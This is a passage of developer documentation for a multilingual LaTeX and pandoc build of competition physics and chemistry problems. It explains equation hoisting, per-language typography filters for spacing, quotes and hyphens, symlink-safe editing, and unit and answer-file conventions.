appears. Assert instead that the *maths* did not move: convert to TeX, normalise the wrapper away,
and every change should be a display going from `\[ … \]` to `\begin{equation}…\end{equation}`
with its label. 32 went that way in `pool`.

## `$${ … }$$` is on its way out

It was DGS's own shorthand for an aligned display, and it works only because
`Convertor.pre_regexes` rewrites its two delimiters into `\begin{aligned}` and `\end{aligned}`
with a pair of per-line regexes. A custom extension no Markdown reader knows, for a form standard
LaTeX already has, rewritten by a line-oriented pass and therefore fragile in all the ways a
line-oriented pass is. The fewer of those the better.

`|align` no longer emits it: `MathObject` writes the longhand directly now, the same shape as
`arr` -- `\begin{aligned}` four spaces in, where `disp` puts its content, and the rows eight.

**The way out is to hoist, not to rewrite in place.** The block moves into `eq:` and the source
calls `(§ eq.<key>|align('.') §)`; `MathObject` then writes the longhand, which is exactly what
the rewrite was producing. Writing `\begin{aligned}` into the source by hand would trade one
local dialect for a block that is still a per-language copy -- the duplication everything else
here exists to remove. **A block that stays in the source stays as `$${ … }$$`.**

**Only a block that already carries a `{#eq:…}` label can go**, because the key becomes the
label: hoisting an unlabelled one would *give* a solution's display a number it never had and
renumber everything after it. Those wait on `solution-unlabelled`, which asks the prior question
of whether they should have been numbered at all.

62 went in the first sweep, 12 on 2026-10-06 across nine problems in `chem/02` and `chem/03`,
and the last **47 on 2026-10-07** -- 41 in `chem/01`, five in `02`, one in `04`. Those had been
out of reach until every chem display was given a label, which is what made them hoistable at
all. **Four are left in the whole repository**, and none of them can go: `chem/01/štrajk` has one
in its statement and one in its answer, `chem/02/pojmy-dojmy` and `chem/02/stechiolucka` one
apiece in their statements. A statement never numbers its equations and an answer is a value
rather than a step, so there is no label for a key to come from. (`phys/errors/26.md` and `28.md`
hold one apiece as well, but those are prose *about* a source quoting the shorthand, not blocks
to hoist.)

Three things that last twelve settled, each of which the next sweep will meet again:

- **A hoist keeps `|align` even where `|arr` is the right filter.** `veronikin-roztok`'s
  `&=&&` … `&+&&`, `oceľ`'s `\ce{… &- … &&-> …}` and `alchymisti`'s `&= … &\doteq` all carry two
  relations in a row, which `aligned` sets ragged. They stay `align` because the shorthand always
  expanded to `aligned`: changing the environment moves the page, and that is a conversion with
  its own gate, not a hoist.
- **A trailing `. \\` is output, not whitespace.** A row separator before `\end{aligned}` sets an
  empty row, so the three blocks that end that way keep the whole tail in the body and take a bare
  `|align`. Passing the punctuation to `|align('.')` emits the same string as leaving it on the
  last row, so the choice is only about which blocks end cleanly.
- **`str.isidentifier()` is not the test for whether a label can become a key.**
  `chem/02/zmätená-tereza`'s was `tlmivý`, which *is* a valid Python identifier -- Python 3 takes
  Unicode -- while `ValidIdentifier` in `core/builder/context/context.py` is
  `^[A-Za-z_][A-Za-z_0-9]*$`, ASCII only. The schema refuses it, not the language. It is `buffer`
  now.

`seminar` holds 127 more and `scholar` nine. Those were left out when the reason to hoist was
thought to be drift alone; it is not, so they are in scope and simply not done yet. `fks-naboj`
is not ours to touch.

The gate for that sweep is one stage lower than usual, and worth knowing. The rendered Markdown
*must* move -- shorthand to longhand is the point -- so byte-identity is asserted on the
**converted TeX** instead, normalised for leading whitespace: `|align` indents `\begin{aligned}`
four spaces and its rows eight where the rewrite left them at zero and four, and leading space
inside a maths environment is nothing to TeX. 132 of 133 files passed that; the one that did not
was an unrelated edit already in the working tree.

One trap, caught by the gate rather than by reading. A regex for the block that lets its body
run to the next `}$$` will start at an *unlabelled* opener and close at a later labelled one,
swallowing the prose between them into the equation. The body has to exclude a closer of its own.

The rewrite regexes stay until the last of them is gone. The audit's `aligned-shorthand` reports
each one and names the `eq:` key it should take; `mdcheck` no longer whitelists it. Both used to
say the opposite -- `aligned-longhand` reported `\begin{aligned}` and asked for `$${`, because
`MathObject` had a format spec for each and the same equation in two spellings read as two
equations. There is one spelling now.

## The build inserts the non-breaking spaces, not you

A one-letter word must not end a line in Slovak, Czech, Polish, Russian or Ukrainian, and a
German abbreviation wants a thin space between its halves. Both used to be typed by hand --
`v\ zime`, `d.\thinspace h.` -- which is how the rule came to live only in authors' heads: it
was applied to some prepositions and not others, applied in English where the language does not
want it (`the\ velocities of\ both sound`, `18/submarine/en`), carried into `pl/` and `ru/` by
translators copying a Slovak file, and honoured in exactly two of the German solutions.

The rule belongs to the language being built, so **`core/filters/spacing.lua` does it**, and
authoring prose needs nothing. It is a pandoc Lua filter, listed after `quotes.lua` in
`Convertor.call_pandoc`, and the word lists live in `core/i18n/<lang>.yaml` under `typography:`:

    typography:
      singles: ['a', 'i', 'k', 'o', 's', 'u', 'v', 'z']
      nbsp_pairs: ['t. j.', 't. z.']
      thin_pairs: []                  # German's `d. h.`, `z. B.`, `u. a.`

`default.yaml` holds none of it, for the reason it holds no `words:` -- `merge()` would make one
language's list the fallback for every language, and English inheriting Slovak's prepositions is
the failure this is meant to end. Both cases of a single are derived in Python, so list a letter
once. A language that declares nothing gets nothing.

**It is in the AST, and that is the whole argument.** Pandoc has already decided what is prose:
`Math`, `Code`, `RawInline`, `RawBlock`, image and link targets and every attribute are separate
node types, so a rule written over `Str` and `Space` cannot reach them. Nothing has to be
re-detected, and nothing can be re-detected wrongly -- which a regex bank in `preprocess` would
have to do for `$…$`, `\qty{}`, fenced code, pipe tables, URLs and `![](path)`, one line at a
time. It also matches `SoftBreak`, not only `Space`: with `--wrap=preserve` the authored line
break survives into the TeX, where a newline is an ordinary breakable space, so a preposition
at the end of an authored line would otherwise still end a typeset line.

What it emits is Unicode -- U+00A0 and U+202F -- which pandoc's writers turn into `~` and `\,`
for LaTeX and into the characters themselves for HTML. One filter, both formats.

**Writing `\ ` by hand is still allowed and still correct**; it is the override for a case the
language rules miss, not the routine. Pandoc reads it as U+00A0 inside the `Str`, so there is no
`Space` left for the filter to touch and it cannot be doubled.

### What the sweep left behind, and why

`phys` has been swept: 3 115 of its 3 929 hand-written `\ ` are gone, decided one at a time by
the build itself -- remove the escape, convert both versions, keep the removal only when the TeX
is byte-identical. **814 stay, and they are not leftovers.** Almost all of them glue a word to
something the filter does not look at, because the filter's rule is about the token on the *left*
being a one-letter word:

- **497 `word\ $maths$`** -- `rýchlosťou\ $v$`, `pri dĺžke\ $L$`. A noun and the symbol it names.
- **33 the other way round** -- `aspoň $k$\ metrov`, `body $A$\ a\ $B$`.
- **23 `word\ \macro`** and **12 `\macro\ word`** -- `$R_x = 0\ \Omega$`, `\frac{c}{c-v}\ f`.
- **25 around numbers** -- `v bode\ 3`, `5\ dvojíc`, `medzi stavmi 1\ a\ 4`.
- **11 before a Jinja tag** -- `kolečko se\ (§ big §) zuby`.
- **183 word to word**, which is where the languages differ: `ve`×18 and `ze`×6 in Czech,
  `a`×24 and `the`×8 in English, `egy`×7 in Hungarian, `so`/`do`/`na` in Slovak.

Leave them. A rule for "a noun and its symbol" would need to know which noun, which is a job for
an author and not for a filter.

`errors/` holds 13 more, in prose *about* the sources, and those stay too.

The metas held 343, but **340 of them were never markup**: PyYAML wraps a long double-quoted
scalar by ending the line with `\` and opening the next with `\ `, the `\ ` restoring the space
the fold would otherwise eat. In a venue's team list that `\ ` *is* the space between two names,
so stripping it merges them, silently. Those scalars are now unwrapped onto single lines -- 631
lines joined across 31 files -- and the escapes are gone with them. Two shapes had to be undone
and in this order: a break at a space (`…Galuska-Tomsits\` + `\ Ádin`) rejoins with a space, a
break inside a word (`…ker\xFC\` + `let"`) with nothing. Every file was re-parsed and asserted
equal to what it parsed to before; that assert is the only reason to trust the transform.

Line length does not matter in these files -- they are a registration export, not prose.

What is left in the metas is 3 real `\ `, each a `number\ unit` inside an `eq:`.

### The quotation marks are the language's, in both formats

`"dačo"` becomes a `Quoted` node and each writer renders it, by a **different mechanism**, and
only one of the two was ever finished:

- **LaTeX** gets `\enquote{}` and csquotes sets the marks at typeset time, configured by the
  `\setquotestyle` that `build/core/i18n/<lang>.tex` opens with. The booklet has always been
  right, and this is also what gives nesting -- a quote inside a quote takes the inner pair --
  for free.
- **HTML** has no csquotes to ask, so pandoc's writer emitted **its own** marks, which are
  English: `“dačo”` on every page of every language but English, where Slovak and German set
  `„dačo“`, French `« dačo »` and Spanish `«dačo»`.

`core/filters/quotes.lua` does the HTML half now, from the same `quotes:` block in
`core/i18n/<lang>.yaml` that `override.jtex` configures csquotes from -- one statement of what a
language's marks are, two formats reading it. French is why the strings are taken as written
rather than assembled: its marks carry their own spacing.

It had been noticed. `core/tests/test_convertor.py`'s `TestQuotes` asserted `„dačo“` for both
formats and was skipped on **2023-12-11** with the note *"We have switched to \enquote for
LaTeX, HTML port underway"*. Three years is a long time for ten tests to assert nothing while
looking as though they do: the class was right about the intent, wrong about the mechanism for
LaTeX, and the HTML half it was waiting for had never landed. Both halves are live again, and
all 171 of volume 29's built `.tex` are byte-identical across the change -- this is a web fix
and touches nothing in print.

### A hyphen that repeats itself

Five of the twelve languages repeat the hyphen when a word breaks at one: `anti-inflamatório`
sets as `anti-` / `-inflamatório`, never `anti-` / `inflamatório`. **Which five was swept against
each language's own authority, not assumed**, because the answer is not guessable — the two
Slavic languages that repeat and the two that do not sit side by side.

| | repeats? | source |
|---|---|---|
| Czech | **yes** | ÚJČ, *Internetová jazyková příručka* §164, after ČSN 01 6910: *"Pokud se spojovník objeví na konci řádku a nenaznačuje neúplné slovo, opakuje se na začátku řádku dalšího"* — `česko-` / `-polské` |
| Slovak | **yes** | STN 01 6910: *"Ak je spojovník na konci riadka, musí sa zopakovať aj na začiatku nasledujúceho riadka"*, and it lists the omission among the commonest errors |
| Polish | **yes** | PWN, rule [196] — `czarno-` / `-białe`, `warmińsko-` / `-mazurskie` |
| Portuguese | **yes** | Acordo Ortográfico 1990, **Base XX, item 6** — `ex-` / `-alferes`, `vice-` / `-almirante` |
| Spanish | **yes, with an exception** | RAE, *Ortografía* 2010 — `léxico-` / `-semántico`, **but not** before a proper noun: `Ruiz-` / `Giménez` |
| German | no | Duden: the Bindestrich *"gilt bei der Worttrennung am Zeilenende gleichzeitig auch als Trennungsstrich"* |
| French | no | OQLF: *"on ne le répète donc pas au début de la ligne suivante"* |
| Hungarian | no | AkH. 12th ed. §238: *"a kötőjelet csak a sor végén tesszük ki. Ennek a sor elején való megismétlése csak szakmunkákban szokás"* |
| Russian | no | Milchin: *"при переносе слов с дефисом последний обычно не повторяется"*; some sources advise not breaking at a hyphen at all |
| Ukrainian | no | the Правопис's технічні правила переносу do not state it |
| English | no | no style guide prescribes it |
| Farsi | n/a | hyphens are rare and compounds are joined with ZWNJ, not hyphens |

**The Spanish exception is the one that matters here**, and it is Spanish's alone: a capital
already shows the hyphen is not a division mark, so `Gay-Lussac`, `Navier-Stokes` and
`Gutenberg-Richter` must *not* repeat. Slovak is the opposite — STN gives `Rakúsko-Uhorsko` and
`Bratislava-Ružinov` as cases that do. `typography: repeat_hyphen_not_before_capital` carries it,
and only `es` sets it.

Portuguese needs the rule most often, because enclitic pronouns put a hyphen inside ordinary
verbs — `encontra-se`, `deu-lhe`, `colocou-o`.

**A hyphen joining a digit to a word must not break at all**, and that has to be said out loud
rather than left to omission. Czech typography forbids dividing `3-dílný` or `10-procentní` at
the spojovník, the Ukrainian Правопис forbids separating a grammatical ending from its digits
(`10-й`), and the Russian rules forbid it for `2-местный`, `Боинг-767` and multi-digit numbers.
Since the five repeating languages carry a lowered `exhyphenpenalty`, a hyphen merely *left
alone* would be freely breakable — so the filter emits `\nbhyphen` (an `\mbox{-}`, no
discretionary) whenever a digit sits on either side. Slovak has 70 of these in its sources,
`10-stupňovej` and `12-krát` among them.

**Russian is deliberately not in the table.** Its own rules *permit* the break — `сет-клин` and
`монотип-клавиатура` are their examples — they merely do not repeat the hyphen, so a blanket
`exhyphenpenalty: 10000` for Russian would forbid what the norm allows. What Russian forbids is
the digit case, which is the paragraph above and is not Russian-specific.

Authoring needs nothing: `core/filters/hyphens.lua` puts `\rephyphen` wherever a declaring
language has a hyphen between two letters, the same way `spacing.lua` handles the non-breaking
spaces and for the same reason — a hyphen in these sources is far more often *not* prose
(`northern-sun.svg`, `{#fig:drag-queen}`, `forbid-literal-units=false`, `$a-b$`) and pandoc has
already sorted those into node types a `Str` rule cannot reach. A language opts in with
`typography: repeat_hyphen: true`; one that declares nothing keeps the plain hyphen.

Unlike `spacing.lua` it is **LaTeX only**. That filter emits Unicode and serves both writers from
one rule; no Unicode character repeats a hyphen at a break — U+00AD SOFT HYPHEN inserts one but
does not repeat it — so HTML keeps the plain hyphen.

**Two things about the macro, both of which cost a rebuild to find.** It is
`\mbox{-}\discretionary{}{-}{}` in `core/latex/hacks.tex`, and neither half is arbitrary:

- The pre-break list is **empty**, with the hyphen written before the discretionary. TeX governs
  a discretionary break by `\exhyphenpenalty` when the pre-break list is empty and by
  `\hyphenpenalty` when it is not — so babel's own `\babelhyphen{repeat}`, which is
  `\discretionary{-}{-}{-}`, is governed by `\hyphenpenalty` and **does not break at all** here.
  Written this way the two penalties stay independent, and whatever `dgs.cls` does to ordinary
  hyphenation cannot switch this rule off.
- The hyphen is in an **`\mbox`**, because TeX inserts a breakpoint of its own after an explicit
  hyphen character, that one sits *before* the discretionary, and it costs the same
  `\exhyphenpenalty`. With both legal TeX takes the earlier and the hyphen is not repeated — a
  bug that shows up only on words short enough for the two breakpoints to compete, which is why
  `anti-inflamatório` looked right while `encontraram-se` did not. `\char`\-` does not help: it is
  still an explicit hyphen to the line breaker.

The rule is inert unless the language also lowers `latex: exhyphenpenalty`, which is the only
thing that decides whether the break may happen at all; the three carry 50, TeX's own default.
Lowering it from the ban changed nothing in volume 28 — all three booklets build with zero
hyphen-broken lines — so this buys a breakpoint for the lines that need one and costs nothing
elsewhere.

### Where the per-language lists come from

Each `typography:` block cites its source, because the lists are transcribed, not invented.

- **Czech** -- ČSN 01 6910 by way of the Institute of the Czech Language: `k, s, v, z`, `o, u`,
  `a, i`. The vocalised `ve, ze, ke, se` are **not** in the norm, however often they are typed.
- **Russian** -- Milchin §1.4.17.3 enumerates exactly `а, в, и, к, о, с, у`.
- **Ukrainian** -- the rule is stated ("особливо одно- та двобуквеними"), so unlike the two above
  it reaches two-letter prepositions. No source enumerates the words, so the two-letter half is
  the prepositions the sources actually write (`на до за із зі по об`); the conjunction `та` is
  left out on purpose, since gluing it would take a sixth of the Ukrainian text and nothing asks
  for it. This is also why `convertor.py` derives three cases and not two: a sentence opens with
  `Із`, not `ІЗ`, and for a one-letter word the two forms coincide, so the gap went unnoticed.
- **Hungarian has no such rule and declares no `singles:`.** The standard reference on Hungarian
  technical typography is explicit that it used to: *"Ma már eltörhető a sor az egybetűs szavak
  után (a, e, ó, ő, s) … A jóval korábban készült [forrás] nem engedi meg a sorvégi egybetűs
  szavakat."* The seven `egy\ ` in the Hungarian sources are an author's preference.
- `я` was in the Russian and Ukrainian lists and is a pronoun; no rule covers it, so it is gone.

### Raw TeX font switches are banned too, and for a worse reason

`{\it …}`, `{\bf …}`, `{\em …}` -- the pre-LaTeX2e switches -- do not survive Markdown.
**Pandoc escapes the braces**, so `{\it x}` reaches the TeX as `\{\it x\}`: the braces print
as literal characters and the switch is left **unguarded**, changing the font for everything
after it to the end of the document.

`17/necklace`'s statement carried one, and it was the only one in the corpus. It printed
`{Trojuholníky s nulovým obsahom neuvažujte.}` with the braces showing on page 2, and set the
remaining 34 pages of the Slovak booklet in italic -- every statement after it, every solution,
the `Výsledky` title and every answer. Nobody had noticed in eleven years, because italic text
reads as a deliberate choice and nothing in the build complains.

Write `_…_` and `**…**`, which become `\emph{}` and `\textbf{}` and are scoped. And note the
trap in the other direction, which is what made this hard to see: **`\emph` toggles**, so inside
the leaked italic an `_…_` came out *upright*, and the two answer notes that used it looked
deliberately un-emphasised. The way to tell a leak from a choice is to set the same text with no
markup at all -- if plain prose comes out italic, something upstream is leaking.

### `\,` is still banned in the source

`\,` looks like the obvious spelling of a thin space and **does not work**. A backslash before
punctuation is a Markdown escape, so `d.\,h.` reaches the TeX as `d.,h.` -- a literal comma
inside the word, silently. The `tgc` rule flags `\,`, `\;` and `\.` for exactly this reason.
`\thinspace` is the escape hatch for a pair `thin_pairs:` does not know: it survives pandoc
verbatim because it is a control word, and LaTeX defines it as `\,` outright (`latex.ltx`:
`\let\thinspace\,`), so the typeset result is identical. Prefer adding the pair to the YAML.

U+202F NARROW NO-BREAK SPACE also works -- pandoc turns it into `\,` -- but never write one:
it is invisible in a diff, and Python's `str.isspace()` is true for it, so a whitespace pass
will flatten it to a plain space and quietly widen the gap. That happened once already. The
same goes for using one as a preposition's space; that was never thin in the first place. Nine
chemistry problems had 57 of these from a word processor; they are gone.

### What the filter does not reach

215 `.jtex` templates never pass through pandoc, and 29 of them contain a hand-written `\ `.
In TeX `\ ` is plain control space and **breakable** -- `~` is `\nobreakspace`
(`latex.ltx:6908-6911`) -- so `s\ úlohou` in `29/languages/sk/instructions-inner.jtex` does not
prevent the break it was written to prevent. Those want `~`, and nothing inserts it for them.

## Trailing whitespace — two kinds of it mean something

Strip trailing whitespace freely **except** in two cases, both of which a sweep has
already broken once:

- **A space after an odd run of backslashes is escaped.** That is the `\ `
  non-breaking space above. Strip the space and the bare `\` left behind is a
  Markdown hard line break -- `~` becomes `\hfill\break` in the TeX. An *even* run
  is escaped backslashes and the space after it is ordinary. Eleven `answer.md`
  files used to open with one of these; they do not any more (see *A picture as the
  whole answer* below), and the only file left ending a line with one is
  `chem/02/oganesón`, whose six are the spacing between orbitals inside a `$$` block.
- **Two or more spaces before a line with content force a line break.**
  `chem/02/hviezdoslavov-kubín` is a poem and needs them between its verses,
  `chem/04/zase-nmr` hangs NMR data under each list item, and `FKS/39/1/2/06` holds
  a three-line author byline inside one italic span. The same spaces before a
  *blank* line are inert -- a break at the end of a paragraph does nothing.

A line that is *entirely* whitespace is never either of these, since a break needs
content before it. Empty it -- but check what it renders to first: volume 24's
Farsi statements each ended with a lone U+2003 EM SPACE, which pandoc set as its own
paragraph, so removing them changed the page rather than merely tidying it.

`core/audit/checks.py`'s `trailing_whitespace_is_meaningful` is the one place this
rule lives; the `encoding` check calls it, and a sweep should too.

## Symlinks — check before any bulk edit

**84 files under `source/` are symlinks, and `Path.write_text` follows them.**
A script that rewrites files per language will hit the same real file once per
link, and a second edit applied at offsets computed from the original text
shreds it.

    source/naboj/phys/27   78   cs/solution.md -> ../sk/solution.md, es -> ../en
    source/naboj/phys/26    4   truth-or-dare-elmag, four languages
    source/naboj/phys/00    2

(Those four counts are from the sweep that wrote this section and have not been refreshed;
scholar's three were a shared picture in `TA1/2018`, `2019` and `2022` and went when the course
stopped being split by year. The rule is what matters, not the tally.)

They are deliberate: a translation nobody has written yet mirrors its master
rather than keeping a stale copy, which is how `28/turntable` came to hold
physics that `sk` had already corrected. `NabojValidator` agrees, typing these
entries `FileOrLink`.

So in any script that edits sources:

- resolve first and write each real file once — keep a `set` of
  `path.resolve()` and skip a path already written;
- never assume "one file per language": 41 Czech and 43 Spanish solutions are
  not files;
- do not "fix" a mirrored translation by editing it, or the edit lands on `sk`
  or `en`.

This has bitten once and nearly twice. Hoisting equations in volume 27 corrupted
88 files exactly this way; volume 26 escaped only because its four links sit in
`truth-or-dare-elmag`, which has no equations to hoist. The renderer was
perfectly happy both times — it was caught by diffing pandoc's output before
and after. Reading through a symlink is safe; writing is not.

**And the editor was doing it with one keystroke.** `/api/save` wrote with `Path.write_text`,
which follows, so opening `pl/solution.md` -- a link to `en/solution.md` -- and saving rewrote
the English source under a filename that said Polish. `write_through` in `tools/editor/app.py`
refuses by name now and says what the link points at, for all three write sites (`meta.yaml`,
`words.yaml` and every target). Breaking the link to write a real file would silently undo a
deliberate mirror, which is worse than saying so. The same guard is what stops a `meta.yaml`
that arrives from a content repository as a link to something in `$HOME`.

## Editing problem text

- Problem and solution prose is authored deliberately. Fix mechanical/style
  violations; do not reword, shorten, or drop words to satisfy a checker.
- The 120-char limit applies to the **source** line. Lines that only exceed it
  *after* substitution are fine and should be left alone.
- Long `eq:` entries wrap as YAML `|` block scalars — that is the idiom for
  keeping meta.yaml under the limit.
- **A `magnitude:` in scientific notation must be written `1.0e+15`.** YAML 1.1 wants both a
  decimal point *and* a sign before it will read an exponent as a number, so `1e15`, `1e+15`
  and `1.0e15` all parse as bare **strings**. **The schema now rejects that**, naming the key —
  `magnitude` is `Or(int, float)`, and a string there is never anything but this mistake.
  `27/kamiokande`'s neutrino flux is the worked example. Until it did, nothing complained at
  that point and the first sign of trouble was `derived:` reporting `unsupported operand
  type(s) for /: 'str' and 'float'`, a long way from the cause.
- **Spell a unit the way pint spells it**, because `values:` and `derived:` render through pint
  and anything else blocks a hoist. Three pairs, all of them identical on the page -- a probe
  compiled against `dgs.cls` prints `150 kg` and `1000 kg/m3 5 m2` from either side -- so this is
  a source convention, not a typographic one:

  | write | not |
  |---|---|
  | `\kilo\gram` | `\kilogram`, and likewise any unit siunitx also offers as one macro |
  | `\metre\cubed`, `\metre\squared` | `\cubic\metre`, `\square\metre` |
  | `\metre` | `\meter` |

  The cost of getting it wrong is invisible until you try to hoist: a solution writing
  `\qty{1000}{\kilo\gram\per\cubic\metre}` cannot be pointed at the value holding that same
  number, because the rendered output moves and the byte-identity gate refuses it. `21/moonshine`
  is the worked example -- once respelled, its four languages' literal water density became
  `(§ const.density_water.approx §)`. `20/see-the-sun` had `\metre` in `sk` and `\meter` in `en`
  and `hu`, which is the same defect wearing a different hat.

  phys and chem are clean. The 35 in `seminar` and 32 in `fks-naboj` are not ours to touch.

- **A year is `\year` and prints `yr`, not ISO's `a`.** SI has no year at all -- the brochure's
  accepted non-SI times stop at the day -- so nothing is being broken: the choice is ISO 80000-3's
  `a` (the Julian year, 365.25 d, which is also what pint means by it) against astronomy's `yr`.
  `a` is also the are, which is why `ha` is a hectare and why a prefixed year cannot be read; and
  in a formula it collides with the commonest variable name there is. `FKS/38/2/3/07` sets
  `a = 1 au a P = 1 a` -- the semi-major axis, the Slovak conjunction and the unit, two of them
  adjacent.

  **The symbol lives in two places and they must agree.** `core/latex/siunitx.tex` is what the
  booklet prints; `core/builder/jinja.py` reorders pint's aliases, because a unit's symbol is
  simply the first one and `~P` is what `|txt` writes into an SVG label or a gnuplot axis. Change
  one alone and the booklet says `yr` while the drawing beside it says `a`. Writing `'a'` as a
  unit in a meta still parses and is still a year, so nothing had to be respelled: all 172 renders
  of the twelve problems that carry one came back byte-identical, and the only thing that moved in
  volume 29 was the two printed symbols in `disappearth`.

> **Which way round a compound unit's denominators go is unresolved, and deliberately parked.**
> pint normalises `kJ/(kg·K)` to `kJ·K⁻¹·kg⁻¹`, so it prints **`kJ/(K kg)`** where an author
> writing the unit by hand prints `kJ/(kg K)`. Unlike `\kilogram` above this is *not* cosmetic:
> `per-mode` is set to a fraction, so the symbols genuinely swap places on the page.
>
> The cost today is two literals, and they are the same literal. `11/pudding` and
> `18/shower-heater` both write `\qty{4.2}{...}` and `\qty{4180}{...}` for water's heat capacity
> while `values.c` holds the same number, and in each it is the only number in the problem still
> written out twice -- everything else in both is hoisted. Any problem whose `values:` carries a
> compound unit with two denominators will hit the same wall.
>
> Settling it means choosing whether the booklet prints pint's order or the author's, and if the
> author's, giving the quantity a way to say so. Not urgent; do not silently reorder a printed
> unit to make a hoist go through.

- **How to spell a fraction — four tiers, in order.**
  1. **A Unicode vulgar glyph**, wherever the fraction is a standalone value, and
     above all in a mixed number: `33\OneThird`, `666\TwoThirds`. `core/latex/math.tex`
     defines nine — `\OneHalf`, `\OneThird`, `\TwoThirds`, `\OneQuarter`,
     `\ThreeQuarters`, `\OneEighth`, `\ThreeEighths`, `\FiveEighths`,
     `\SevenEighths` — and they are the whole set because MinionPro has no glyph for
     fifths, sixths, sevenths, ninths or tenths. **A missing glyph is not a compile
     error**: xelatex writes `Missing character:` to the log and sets nothing, so a
     `\TwoFifths` would silently vanish off the page.
  2. **`\dfrac`** in an answer file, where a full-height fraction is wanted — that is
     where 251 of the repository's 309 `\dfrac` uses already are.
  3. **`\nicefrac` only inside `^{}` and `_{}`**, where `\frac` would stack a
     full-size fraction at script size: `x^{\nicefrac{2}{5}}`,
     `\int_{-\nicefrac{\ell}{2}}`.
  4. **`\frac`** everywhere else, prose included, and for a coefficient inside a
     formula: `\frac{1}{2} m v^2` stays, and `\frac{r}{2}` inline is right.

  `\nicefrac` used to be tier 4's answer and is not any more. It stays *defined*
  regardless — `math.tex` takes it as one of `\Drv`'s fraction styles, so removing the
  macro would break the derivative notation.
- **A spaced connective is a macro, never its spelling.** `\Implies`, not
  `\quad\Rightarrow\quad`; `\Iff` and `\ImpliedBy` for the other two arrows, and `\LAnd`,
  `\LOr`, `\LXor`, `\LNand` for the logical ones. All seven are in `core/latex/math.tex`,
  where the comment above them explains why they are `\NewDocumentCommand` rather than
  `\DeclareMathOperator`: an operator *name* is set upright and given operator spacing, and
  both are wrong for a binary relation.

  The point of the macro is that the spacing is decided once. Written out, it drifts —
  `seminar` had 35 `\quad\Rightarrow\quad` against 26 `\qquad\Rightarrow\qquad`, the same
  connective at two widths, and nothing to say which was meant. They are all `\Implies` now.

  **A bare `\Rightarrow` is a different thing and stays.** Opening a row inside an `aligned`,
  `&\Rightarrow R_p &= \ldots`, the column is the spacing; `\Implies` there would add a `\quad`
  the alignment did not ask for. 21 of those in `seminar` were deliberately left.
- **A display block and its terminal punctuation must agree about the paragraph.**
  Ending in a full stop ends the sentence, so a blank line follows and a new
  paragraph starts — unless the file ends there. Ending in a comma, a semicolon or
  nothing does not, so the prose carries straight on with no blank line between.
  The audit's `display-paragraph` reports the disagreement; it deliberately does
  not say which half is wrong, because a full stop with no break may be a missing
  blank line *or* a full stop that wanted to be a comma, and only the sentence
  says which. Three things exempt it: end of file, a next line Markdown needs a
  blank before anyway (list, figure, heading, another display), and a block
  indented inside a list item, where the next bullet is the break.
- **What follows a display reference on its line must not contradict its punctuation.**
  `(§ eq.x|disp('.') §)` expands to a whole `$$ … $$ {#eq:…}` block, and the filter ends its
  output with a newline — so anything after the closing `§)` begins the line *below* the label.
  That one fact makes two shapes that look alike behave completely differently, and
  `display-trailing-text` is the check.

  **A stop and nothing else is a stray mark.** It lands on its own line inside the display's
  own paragraph, and the page prints a dot floating under the equation — a duplicate as well,
  since `disp('.')` has already set that stop inside the block. Seven sites, every one in a
  single language of its problem, which is the shape of a translator punctuating the sentence
  by hand because that is what prose looks like everywhere else in the file. A `|disp` with no
  argument followed by a comma is the same finding and the opposite fix — the mark belongs *in*
  the filter — so the message names whichever applies.

  **Prose after a display that has already ended the sentence** is the other half: `dispd`
  followed by ` sein.` sets `α = 30°.` and then `sein.` below it, a full stop mid-sentence and
  another at the real end. German's separable verbs are where it shows up, `29/curveball` and
  `29/drenched/de`, and the fix is to drop the filter's argument rather than move the word.

  **Prose after a display that did not end the sentence is correct and is not reported.**
  `22/hop` writes `(§ eq.vxvvxgd|disp(',') §) amelynek két megoldása van.` and renders a comma,
  a line break and the clause — a sentence carrying on round a display. `pool/bouncy-l` chains
  three displays and two connectives on one line and renders all five correctly. The first
  version of this check called those three a defect, on the reasoning that the text "lands on
  the label line"; the renders are byte-identical whichever way the source is written, and that
  is the only thing that settles it. **A plausible account of what the renderer does is not
  evidence about what it does** — this is the second time in one sitting that reading the code
  gave the wrong answer and rendering the file gave the right one.

  One tail is exempt outright: a `]`, closing a construct the display sits *inside* —
  `28/a12-speed` puts a display in an inline footnote in five languages.

  **It was invisible to every other check**, which is worth remembering: `RE_DISPLAY_REF` is
  anchored at end of line, so a trailing stop took the block out of `display-paragraph`'s sight
  entirely. A check that only matches well-formed input cannot report input that is not.
- **An answer file holds the answer, not a sentence about it.** `answer.md` is what a marker
  compares against, so it is the value and nothing else: `\dfrac{k(k+2)}{2k+1}`, not
  `\dfrac{h_2}{h_1} = \dfrac{k(k+2)}{2k+1}`. The symbol on the left restates the question, which
  the marker already has in front of them, and it costs a line of the answer booklet per problem.

  **In the solution the opposite is usually true**: the final display is a step in a derivation
  and the left-hand side says what is being computed. Desirable there, not required, and never
  carried over into `answer.md`.

  Three things earn an `=`, and they have one thing in common -- the left side carries
  information the right side cannot:

  - **Several quantities at once.** `chem/pool/trojroztok` answers
    `V_A = \qty{910}{\micro\litre}, V_B = …`, and without the names the three numbers are a
    puzzle of their own. Seven answers are of this shape.
  - **A ratio whose members are not named by the statement.** `04/energy-ratio` answers
    `E_k : E_p = 15 : 1`; a bare `15 : 1` says nothing about which way round it goes.
    `06/weighted-triangle` and `08/escape-match` are the other two. A ratio that *is* a complete
    value -- one number -- needs no label.
  - **The statement asks for that form**, for instance when it says to give the answer as an
    equation.

  An `=` between **two spellings of the same value** is not this and is always welcome:
  `\qty{960}{\giga\joule} = \qty{9.6e11}{\joule}`, or the factored and expanded forms of one
  expression side by side. 152 answers do it. This is a courtesy to somebody marking under time
  pressure who has to accept whatever equivalent form a competitor wrote down, and it is worth
  most where equivalence is least obvious -- trigonometric answers above all, where
  `\arctan\dfrac{a^2 - b^2}{2ab}` and `\dfrac{\pi}{2} - 2\arctan\dfrac{b}{a}` are the same
  number and nothing on the page says so unless the answer says it.

  A left-hand side that does none of this and only names a symbol is not merely redundant, it is
  **actively harmful**: it puts a second thing on the line for the marker to read past, and it
  invites the reading that a competitor who wrote the value without the symbol has answered a
  different question. Delete it.

  **phys has been swept: 337 answer files lost their symbol**, in two passes, because the first
  classifier was too strict -- it refused a subscript containing a digit (`E_1`), a macro
  (`\FDiff{t}`) and a primed symbol (`q'`), and it refused any file with prose after the answer,
  all of which are the same shape. Every removal was checked against its `HEAD` version one file
  at a time, and all 337 were a clean prefix deletion with nothing else moving.

  The classifier has to refuse one thing that looks like a symbol and is not: a head containing
  `(§`. `(§ result §) = …` is a rendered value, and deleting the left-hand side there deletes the
  answer. Nine remain outside phys -- one in chem, eight in `fks-naboj`, which is not ours to
  touch.

